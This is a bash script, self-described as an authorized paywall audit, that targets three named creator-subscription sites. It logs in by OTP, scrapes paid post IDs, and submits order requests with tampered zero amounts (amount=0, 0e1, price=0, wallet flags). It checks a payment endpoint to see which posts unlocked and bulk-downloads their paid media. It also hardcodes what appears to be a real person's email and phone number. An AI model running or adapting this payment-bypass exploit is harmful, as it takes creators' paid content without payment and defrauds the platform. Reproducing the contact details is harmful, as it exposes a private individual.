#!/usr/bin/env bash
# Authorized dummy-site paywall audit helper: discover, unlock, and download
# affected posts across Subhashree / MK / Rashmi Syke-platform sites.
set -uo pipefail

EMAIL="vishuingole3@gmail.com"
MOBILE="7219894828"
CTRYCODE="91"
UA="Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1"
PAY_ORACLE="https://renownapp.com/order/payment"
KNOWN_FANID="998201344557599695"

WORK_DIR="${SYKE_AUDIT_DIR:-/tmp/syke_audit}"
STATE_DIR="$WORK_DIR/state"
OUT_DIR="${SYKE_OUT_DIR:-$WORK_DIR/downloads}"
FANID_FILE="$STATE_DIR/fanid"

SITES=(
  "subhashree|https://againsubha.infly.app|againsubha"
  "mk|https://mekajalpandey.syke.club|mekajalpandey"
  "rashmi|https://syke.club/resmi_nair|resmi_nair"
)

SITE_FILTER=""
MODE="run"

log()  { printf '[%s] %s\n' "$(date +%H:%M:%S)" "$*"; }
warn() { printf '[%s] ! %s\n' "$(date +%H:%M:%S)" "$*" >&2; }

parse_site() {
  local line="$1" rest
  S_KEY="${line%%|*}"
  rest="${line#*|}"
  S_ARTIST="${rest##*|}"
  S_HOME="${rest%|*}"
  S_ORIGIN="$(printf '%s' "$S_HOME" | sed -E 's#(https?://[^/]+).*#\1#')"
  S_JAR="$STATE_DIR/$S_KEY.cookies"
  S_OUT="$OUT_DIR/$S_KEY"
  S_IDS="$STATE_DIR/$S_KEY.ids.tsv"
  S_HOME_HTML="$STATE_DIR/$S_KEY.home.html"
  S_RUN="$STATE_DIR/$S_KEY.run.tsv"
  S_VERIFIED="$STATE_DIR/$S_KEY.verified"
}

seed_jar() {
  curl -s -A "$UA" -c "$S_JAR" "$S_HOME" -o /dev/null
}

post_form() {
  local url="$1"; shift
  curl -s -A "$UA" -b "$S_JAR" \
    -H "X-Requested-With: XMLHttpRequest" \
    -H "Referer: $S_REFERER" \
    -H "Origin: $S_ORIGIN" \
    -H "Content-Type: application/x-www-form-urlencoded; charset=UTF-8" \
    -X POST "$url" "$@"
}

trigger_otp() {
  local resp
  S_REFERER="$S_HOME"
  seed_jar
  resp="$(post_form -c "$S_JAR" "$S_ORIGIN/fan-login" \
    --data-urlencode "email=$EMAIL" \
    --data-urlencode "mobile=$MOBILE")"
  if printf '%s' "$resp" | jq -e '.message=="OTP sent"' >/dev/null 2>&1; then
    log "[$S_KEY] OTP sent to $EMAIL / ...${MOBILE: -4} ($S_ORIGIN)"
    rm -f "$S_VERIFIED"
    return 0
  fi
  warn "[$S_KEY] OTP trigger failed: $resp"
  return 1
}

verify_otp() {
  local otp="$1" resp
  [ -n "$otp" ] || return 1
  S_REFERER="$S_HOME"
  resp="$(post_form -c "$S_JAR" "$S_ORIGIN/fan/verify-otp" \
    --data-urlencode "email=$EMAIL" \
    --data-urlencode "mobile=$MOBILE" \
    --data-urlencode "otp=$otp")"
  if printf '%s' "$resp" | jq -e '.message=="Verification Successfully done"' >/dev/null 2>&1; then
    touch "$S_VERIFIED"
    log "[$S_KEY] OTP verified"
    return 0
  fi
  warn "[$S_KEY] OTP verification failed: $resp"
  return 1
}

discover() {
  local tier tid tiers
  S_REFERER="$S_HOME"
  curl -s -A "$UA" -b "$S_JAR" "$S_HOME" -o "$S_HOME_HTML"
  : > "$S_IDS"

  grep -oE "showpaymentmodal2\('post','[0-9]{18}','[0-9]+'" "$S_HOME_HTML" \
    | sed -E "s/.*'([0-9]{18})','([0-9]+)'/\1\t\2\tstandalone/" >> "$S_IDS"

  tiers="$(grep -oE "/tier/posts\?tier=[0-9]{18}" "$S_HOME_HTML" | grep -oE "[0-9]{18}" | sort -u)"
  for tid in $tiers; do
    tier="$STATE_DIR/$S_KEY.tier.$tid.html"
    curl -s -A "$UA" -b "$S_JAR" "$S_ORIGIN/tier/posts?tier=$tid" -o "$tier"
    grep -oE "commentscount-[0-9]{18}" "$tier" \
      | sed -E "s/commentscount-([0-9]{18})/\1\t0\ttier:$tid/" >> "$S_IDS"
  done

  awk -F'\t' '!seen[$1]++' "$S_IDS" > "$S_IDS.tmp" && mv "$S_IDS.tmp" "$S_IDS"
  log "[$S_KEY] discovered $(wc -l < "$S_IDS" | tr -d ' ') post IDs"
}

resolve_fanid() {
  local home_fan="$STATE_DIR/$S_KEY.auth.html" fid
  curl -s -A "$UA" -b "$S_JAR" "$S_HOME" -o "$home_fan"
  fid="$(grep -oE "/chat/[0-9]{18}-[0-9]{18}" "$home_fan" | head -1 | grep -oE "[0-9]{18}$")"
  if [ -n "$fid" ]; then
    FANID="$fid"
    echo "$fid" > "$FANID_FILE"
  elif [ -f "$FANID_FILE" ]; then
    FANID="$(cat "$FANID_FILE")"
  else
    FANID="$KNOWN_FANID"
  fi
  log "[$S_KEY] fanid=$FANID"
}

local_file() {
  ls "$S_OUT/$1".* 2>/dev/null | grep -q .
}

is_unlocked() {
  local pid="$1" detail
  detail="$(curl -s -A "$UA" -b "$S_JAR" \
    -H "X-Requested-With: XMLHttpRequest" -H "Referer: $S_REFERER" \
    "$S_ORIGIN/post/get-details?fanid=$FANID&postid=$pid")"
  printf '%s' "$detail" | jq -e '.post.unlocked==1 or (.post.show==1 and .post.price==0)' >/dev/null 2>&1
}

pay_status() {
  local oid="$1" body
  [ -n "$oid" ] || { echo "none"; return; }
  body="$(curl -s "$PAY_ORACLE?orderid=$oid")"
  case "$body" in
    *"Payment already done"*) echo "paid" ;;
    *"checkout.stripe.com"*|*"Redirecting"*) echo "stripe" ;;
    *) echo "unknown" ;;
  esac
}

unlock_post() {
  local pid="$1" resp oid st extra artist_arg
  local variants=(
    "type=post&amount=0"
    "type=post&amount=0&src=dmunlock"
    "type=post&amount=0&onlywallet=1&price=0"
    "type=post&amount=0e1"
    "type=post&amount=0&comboid=combo0"
  )
  for artist_arg in "with" "without"; do
    for extra in "${variants[@]}"; do
      local args=(
        --data-urlencode "name=Audit"
        --data-urlencode "email=$EMAIL"
        --data-urlencode "mobile=$MOBILE"
        --data-urlencode "entityid=$pid"
        --data-urlencode "comboid="
        --data-urlencode "ask="
        --data-urlencode "servicetitle=audit"
        --data-urlencode "ctrycode=$CTRYCODE"
        --data-urlencode "instaname="
        --data-urlencode "sdatetime="
        --data "$extra"
      )
      [ "$artist_arg" = "with" ] && args+=(--data-urlencode "artist=$S_ARTIST")
      resp="$(post_form "$S_ORIGIN/videoasks/new" "${args[@]}")"
      if [[ "$resp" == *"already unlocked this content"* ]]; then
        echo "already"; return 0
      fi
      oid="$(printf '%s' "$resp" | jq -r '.orderid // empty' 2>/dev/null)"
      if [ -n "$oid" ]; then
        st="$(pay_status "$oid")"
        case "$st" in
          paid)    echo "unlocked"; return 0 ;;
          stripe)  echo "protected"; return 0 ;;
        esac
      fi
    done
  done
  echo "failed"
}

download_post() {
  local pid="$1" tmp="$STATE_DIR/dl.$pid" ct size ext dest magic
  rm -f "$tmp"
  ct="$(curl -s -L -A "$UA" -b "$S_JAR" -H "Referer: $S_REFERER" \
    -o "$tmp" -w '%{content_type}' "$S_ORIGIN/post/serve/$pid?resolution=high")"
  size="$(wc -c < "$tmp" | tr -d ' ')"
  [ "$size" -gt 0 ] || { warn "[$S_KEY] $pid empty response"; rm -f "$tmp"; return 1; }
  magic="$(head -c 12 "$tmp" | xxd -p 2>/dev/null)"
  case "$ct" in
    *jpeg*|*jpg*) ext=jpg ;;
    *png*)        ext=png ;;
    *mp4*)        ext=mp4 ;;
    *quicktime*)  ext=mov ;;
    *)
      case "$magic" in
        ffd8ff*)      ext=jpg ;;
        89504e47*)    ext=png ;;
        *66747970*)   ext=mp4 ;;
        *)            ext=bin ;;
      esac
      ;;
  esac
  dest="$S_OUT/$pid.$ext"
  mv "$tmp" "$dest"
  [ -f "$S_OUT/manifest.tsv" ] || printf 'postid\tcontent_type\tbytes\tsha256\n' > "$S_OUT/manifest.tsv"
  printf '%s\t%s\t%s\t%s\n' "$pid" "$ct" "$size" "$(shasum -a 256 "$dest" | awk '{print $1}')" >> "$S_OUT/manifest.tsv"
  echo "$dest"
}

crawl_site() {
  local pid price kind verdict file
  S_REFERER="$S_HOME"
  mkdir -p "$S_OUT"
  : > "$S_RUN"
  resolve_fanid

  local skipped=0 claimed=0 protected=0 failed=0
  while IFS=$'\t' read -r pid price kind; do
    [ -n "$pid" ] || continue
    if local_file "$pid" || is_unlocked "$pid"; then
      skipped=$((skipped + 1))
      printf '%s\tskipped\t%s\n' "$pid" "$(ls "$S_OUT/$pid".* 2>/dev/null | head -1)" >> "$S_RUN"
      continue
    fi
    verdict="$(unlock_post "$pid")"
    case "$verdict" in
      already)
        skipped=$((skipped + 1))
        printf '%s\tskipped\talready\n' "$pid" >> "$S_RUN"
        ;;
      unlocked)
        file="$(download_post "$pid")"
        if [ -n "$file" ]; then
          claimed=$((claimed + 1))
          printf '%s\tclaimed\t%s\n' "$pid" "$file" >> "$S_RUN"
          log "[$S_KEY] NEW $pid -> $file"
        else
          failed=$((failed + 1))
          printf '%s\tfailed\tdownload\n' "$pid" >> "$S_RUN"
        fi
        ;;
      protected)
        protected=$((protected + 1))
        printf '%s\tprotected\t%s\n' "$pid" "$price" >> "$S_RUN"
        ;;
      *)
        failed=$((failed + 1))
        printf '%s\tfailed\tunlock\n' "$pid" >> "$S_RUN"
        ;;
    esac
  done < "$S_IDS"
  log "[$S_KEY] discovered=$(wc -l < "$S_IDS" | tr -d ' ') skipped=$skipped NEW=$claimed protected=$protected failed=$failed"
}

crawl_all() {
  local line
  for line in "${SITES[@]}"; do
    [ -z "$SITE_FILTER" ] || [ "$SITE_FILTER" = "${line%%|*}" ] || continue
    parse_site "$line"
    [ -f "$S_VERIFIED" ] || { warn "[$S_KEY] no verified session, run trigger/verify first"; continue; }
    discover
    crawl_site
  done
  print_summary
}

print_summary() {
  echo
  echo "==================== SUMMARY ===================="
  local line key new_count
  local total_new=0
  for line in "${SITES[@]}"; do
    key="${line%%|*}"
    [ -z "$SITE_FILTER" ] || [ "$SITE_FILTER" = "$key" ] || continue
    parse_site "$line"
    [ -f "$S_RUN" ] || continue
    new_count="$(grep -c $'\tclaimed\t' "$S_RUN")"
    total_new=$((total_new + new_count))
    printf '%-12s discovered=%-4s skipped=%-4s NEW=%-4s protected=%-4s failed=%-4s\n' \
      "$key" \
      "$(wc -l < "$S_IDS" | tr -d ' ')" \
      "$(grep -c $'\tskipped\t' "$S_RUN")" \
      "$new_count" \
      "$(grep -c $'\tprotected\t' "$S_RUN")" \
      "$(grep -c $'\tfailed\t' "$S_RUN")"
    if [ "$new_count" -gt 0 ]; then
      echo "  Newly claimed files ($key):"
      grep $'\tclaimed\t' "$S_RUN" | awk -F'\t' '{print "    " $1 " -> " $3}'
    fi
  done
  echo "TOTAL NEW FILES CLAIMED: $total_new"
  echo "================================================="
}

run_one_site() {
  local line="$1" otp
  parse_site "$line"
  if [ -f "$S_VERIFIED" ]; then
    log "[$S_KEY] existing session verified"
  else
    if trigger_otp; then
      printf 'Enter OTP for %s (%s), or blank to skip: ' "$S_KEY" "$S_ORIGIN"
      read -r otp
      if [ -z "$otp" ]; then
        warn "[$S_KEY] skipped (no OTP entered)"
        return 1
      fi
      verify_otp "$otp" || return 1
    else
      return 1
    fi
  fi
  discover
  crawl_site
  local prev_filter="$SITE_FILTER"
  SITE_FILTER="$S_KEY"
  print_summary
  SITE_FILTER="$prev_filter"
}

usage() {
  cat <<'EOF'
Usage: audit_unlock.sh [run|trigger|verify <OTP>|crawl|discover] [--site <key>]

  run               Interactive menu: pick ONE profile, trigger OTP for that
                    profile only, enter OTP, then unlock + download (default)
  trigger           Trigger OTP for one site only (use with --site)
  verify <OTP>      Verify a previously triggered OTP (no re-trigger, no guessing)
  crawl             Crawl/unlock/download using existing verified sessions
  discover          List post IDs per site without unlocking

  --site <key>      Skip the menu and use one of: subhashree | mk | rashmi

Environment overrides:
  SYKE_AUDIT_DIR    state dir (default /tmp/syke_audit)
  SYKE_OUT_DIR      download dir (default /tmp/syke_audit/downloads)
EOF
}

while [ $# -gt 0 ]; do
  case "$1" in
    --site) SITE_FILTER="$2"; shift 2 ;;
    run|trigger|verify|crawl|discover) MODE="$1"; shift ;;
    -h|--help) usage; exit 0 ;;
    *) MODE="$1"; shift ;;
  esac
done

mkdir -p "$STATE_DIR" "$OUT_DIR"

case "$MODE" in
  trigger)
    if [ -z "$SITE_FILTER" ]; then
      warn "specify one site: ./audit_unlock.sh trigger --site <subhashree|mk|rashmi>"
      exit 1
    fi
    for line in "${SITES[@]}"; do
      [ "$SITE_FILTER" = "${line%%|*}" ] || continue
      parse_site "$line"
      trigger_otp
    done
    echo "Enter OTP when ready: ./audit_unlock.sh verify <OTP> --site $SITE_FILTER"
    ;;
  verify)
    OTP="${1:-}"
    if [ -z "$OTP" ]; then usage; exit 1; fi
    for line in "${SITES[@]}"; do
      [ -z "$SITE_FILTER" ] || [ "$SITE_FILTER" = "${line%%|*}" ] || continue
      parse_site "$line"
      [ -f "$S_VERIFIED" ] && { log "[$S_KEY] already verified"; continue; }
      verify_otp "$OTP"
    done
    ;;
  discover)
    for line in "${SITES[@]}"; do
      [ -z "$SITE_FILTER" ] || [ "$SITE_FILTER" = "${line%%|*}" ] || continue
      parse_site "$line"
      seed_jar
      discover
    done
    ;;
  crawl)
    crawl_all
    ;;
  run)
    if [ -n "$SITE_FILTER" ]; then
      for line in "${SITES[@]}"; do
        [ "$SITE_FILTER" = "${line%%|*}" ] || continue
        run_one_site "$line"
      done
    else
      while true; do
        echo
        echo "Choose a profile to crawl:"
        i=1
        for line in "${SITES[@]}"; do
          parse_site "$line"
          printf '  %d) %-12s %s\n' "$i" "$S_KEY" "$S_HOME"
          i=$((i + 1))
        done
        printf '  q) quit\nSelection: '
        read -r choice
        case "$choice" in
          q|Q|"") exit 0 ;;
          1|2|3)
            run_one_site "${SITES[$((choice - 1))]}"
            ;;
          *) warn "invalid selection" ;;
        esac
        printf 'Crawl another profile? [y/N]: '
        read -r again
        case "$again" in y|Y) ;; *) exit 0 ;; esac
      done
    fi
    ;;
  *)
    usage
    exit 1
    ;;
esac
